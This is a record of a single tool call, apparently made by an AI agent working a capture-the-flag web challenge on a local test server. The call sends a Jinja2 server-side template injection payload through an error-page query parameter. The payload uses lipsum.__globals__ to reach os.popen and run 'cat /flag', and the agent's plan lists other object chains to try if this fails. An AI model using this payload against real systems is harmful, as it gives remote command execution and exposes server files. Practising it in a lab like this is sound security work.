# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 用lipsum.__globals__绕过RCE读取flag

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, 无flag则尝试request.application或cycler等内置对象链","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"headers":"Cookie: session=eyJ1c2VyX2lkIjoxfQ.ahfRLA.bORrbX1CwhHKN_Fblm4ifxX8SC4","keyword":"flag","method":"GET","query-params":"error_type={{lipsum.__globals__['os']['popen']('cat /flag').read()}}\u0026error_message=test","redirect-times":0,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:32788/error"},"human_readable_thought":"用lipsum.__globals__绕过RCE读取flag","identifier":"ssti_lipsum_globals_rce","next_movements":[]}
```

